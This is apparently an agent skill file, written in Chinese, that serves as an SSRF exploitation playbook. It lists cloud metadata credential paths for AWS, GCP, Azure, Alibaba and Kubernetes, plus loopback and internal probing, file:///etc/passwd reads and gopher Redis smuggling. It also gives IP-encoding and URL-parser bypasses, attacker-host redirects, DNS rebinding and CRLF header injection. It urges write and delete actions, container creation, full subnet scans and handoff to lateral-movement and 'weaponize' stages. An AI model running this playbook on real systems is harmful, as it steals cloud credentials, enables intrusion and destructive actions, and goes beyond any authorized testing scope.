---
name: ssrf-hunt
description: SSRF 与云元数据利用清单：URL 抓取/图片代理/webhook/回调点定位、内网与回环探测、AWS/GCP/Azure/K8s 元数据路径、协议走私与 IP 编码绕过、盲 SSRF 带外判定与证据绑定。
---

# SSRF 猎取（从 URL 参数到云元数据）

SSRF 的价值不在「能请求外网」，而在**借服务端身份读内网与云元数据**。只证明能访问 `example.com` 不算漏洞；读到元数据里的临时凭据、内网管理面或本机文件才算。

## 激活条件（黑盒信号 → 立即加载，不等阶段推进）

- 参数是 URL / host / 图片地址 / 回调地址 / webhook / 导入地址 / 预览地址 → 立即按本技能测回环与元数据。
- 响应出现 `url`、`fetch`、`proxy`、`webhook`、`callback`、`import`、`preview`、`avatar`、`image_url` 等字段 → 立即做入口矩阵。
- 错误回显出现 `ECONNREFUSED`、`timeout`、`dial tcp`、`getaddrinfo`、`metadata` → 立即按本技能验证内网可达性。

判据与收口：三问按 `finding-gate`，终态断言按 `proof-first`，槽位/交接按 `chain-synth`。

## 1. 找 SSRF 入口

| 入口 | 常见参数 | 观察点 |
| --- | --- | --- |
| 图片/头像代理 | `url`、`image_url`、`avatar`、`src` | 是否回显抓取结果/尺寸 |
| 网页预览/抓取 | `url`、`link`、`target`、`page` | 是否返回标题/正文 |
| webhook/回调 | `callback`、`webhook`、`notify_url` | 是否异步请求、能否看日志 |
| 文件导入 | `import_url`、`source`、`feed` | 是否解析远程内容 |
| PDF/截图服务 | `url`、`html`、`template` | 是否渲染远程页面 |
| 代理/网关 | `proxy`、`host`、`endpoint` | 是否转发响应 |

先用 `patchright-cli network` / `traffic_search` 找真实参数，再用 `curl.exe` 单变量重放；不要只凭参数名猜。

## 2. 基础验证：回环、内网、元数据

按成本从低到高：

1. **回环**：`http://127.0.0.1:<port>/`、`http://localhost:<port>/`，看响应是否不同于外网。
2. **内网段**：`http://10.0.0.1/`、`http://172.16.0.1/`、`http://192.168.1.1/`；用短超时，避免长时间挂起。
3. **云元数据**：见下表；读凭据/实例信息，也可做写操作验证权限。
4. **本机文件**：`file:///etc/passwd`、`file:///c:/windows/win.ini`（看后端是否支持 file 协议）。
5. **内网服务**：常见端口 `80/443/6379/9200/2375/10250/8500/8080`；可探测并执行写命令。

## 3. 云元数据路径

| 云 | 路径 | 说明 |
| --- | --- | --- |
| AWS IMDSv1 | `http://169.254.169.254/latest/meta-data/iam/security-credentials/` | 先列角色名，再取同名 JSON 凭据 |
| AWS IMDSv2 | 先 `PUT /latest/api/token` 拿 token，再带 `X-aws-ec2-metadata-token` | 需要能发 PUT 或头注入 |
| GCP | `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` | 需要 `Metadata-Flavor: Google` 头 |
| Azure | `http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=...` | 需要 `Metadata: true` 头 |
| 阿里云 | `http://100.100.100.200/latest/meta-data/ram/security-credentials/` | 先列角色名 |
| K8s | `https://kubernetes.default.svc/api/v1/namespaces/default/secrets` | 需要 ServiceAccount token（`/var/run/secrets/kubernetes.io/serviceaccount/token`） |
| Docker API | `http://127.0.0.1:2375/version`、`/containers/json` | 可探测并创建容器 |

元数据请求常需要自定义头（`Metadata-Flavor`、`Metadata`、`X-aws-ec2-metadata-token`）；如果 SSRF 点不能带头，试协议走私或找能反射头的入口。

## 4. 绕过矩阵

基础面被拦时按顺序试：

1. **IP 编码**：十进制 `2130706433`、八进制 `0177.0.0.1`、十六进制 `0x7f.0.0.1`、IPv6 `[::1]`、`[::ffff:127.0.0.1]`、短写 `127.1`。
2. **域名解析**：`localtest.me`、`nip.io`、`sslip.io`、`xip.io` 指向回环/内网；自建 DNS 指向 `127.0.0.1`。
3. **重定向**：`http://attacker/redirect?to=http://169.254.169.254/...`；302/307 跟随常绕过只校验首跳的实现。
4. **URL 解析差异**：`http://127.0.0.1@attacker/`、`http://attacker#@127.0.0.1/`、`http://attacker%2f@127.0.0.1/`、反斜杠、大小写、多余 `@`。
5. **协议走私**：`gopher://127.0.0.1:6379/_...`（Redis）、`dict://`、`file://`、`ftp://`；gopher 可构造任意 TCP 字节，注意 URL 编码。
6. **DNS rebinding**：第一次解析到外网通过校验，第二次解析到 `127.0.0.1`；用可控 DNS 的短 TTL 域名。
7. **头注入**：URL 中带 `%0d%0a` 注入 `Host` / `Metadata-Flavor` 等头（看后端 HTTP 客户端是否拼接原始请求）。

## 5. 盲 SSRF：带外与时间

没有回显时，用带外判定：

- **DNS**：`http://<marker>.your-dns-log/`；看 DNS 日志是否命中唯一子域。
- **HTTP**：`http://<marker>.your-http-log/`；看请求方法、头、来源 IP。
- **时间**：`http://10.255.255.1/`（不可达内网）对比外网 URL 的响应时间；差值稳定才算。
- **报错差异**：`ECONNREFUSED`（端口关闭）vs `timeout`（被丢包）vs `200`（可达）可用来扫内网端口；可全量扫网段。

带外命中要能对应到**这一次请求**：marker 唯一、时间对齐、来源 IP 是目标服务端；只有一次 DNS 查询可能是缓存/扫描器，记 `[W级]`。

## 6. 验证与取证

```
1. baseline：正常外网 URL → 记录响应（证明功能正常）
2. proof：内网/元数据 URL → 响应含内网服务 body / 元数据凭据 / 唯一 marker
3. 复现：换一个内网目标或 marker 再发一次，排除缓存
4. 绑定：traffic_refs 成对（baseline + proof）；evidence 写清 URL、绕过手法、响应关键行
5. 落槽位：[槽位:network] 可达内网段/端口；[槽位:credential] 元数据临时凭据；[槽位:endpoint] 内网管理面
```

- 元数据凭据的存活/权限判定归 `cred-hunt` 的凭据可用性判定，可继续验证写入/删除/计费权限。
- 证据分级与报 finding 门槛按 `finding-gate`。
- 报告里凭据保留原文或可定位前缀；内网 IP/端口保留，便于复核。

## 7. 常见误判

- **只能访问外网**：`http://example.com` 返回 200 只证明服务端能出网，不是 SSRF 漏洞。
- **DNS 命中即 SSRF**：DNS 查询可能来自解析器/扫描器；要看到 HTTP 回连或内网响应体。
- **回显的是前端渲染**：图片代理返回的是前端占位图，不是服务端抓取结果；看响应头/大小/时间。
- **403/挑战页**：WAF 拦截不是内网响应；换编码/重定向/协议再试，没有新信息就换面。
- **元数据 401**：IMDSv2 需要 token，不能因为 401 就判不可达；试 PUT 拿 token 或找带头注入的入口。

## 8. 收口

命中后按 `chain-synth` 打 `[槽位:network]` / `[槽位:credential]` / `[槽位:endpoint]` 并写 `[交接]`；元数据凭据交 `cred-hunt` 做存活/权限判定，内网可达但无凭据时用 `[槽位:network]` 写 fact + `[交接]`（下一环应做：内网侦察与横向交 `internal-recon`，内网服务利用交 `internal-service`，需建通道/多层内网交 `tunnel-pivot`），交付按 `weaponize`。
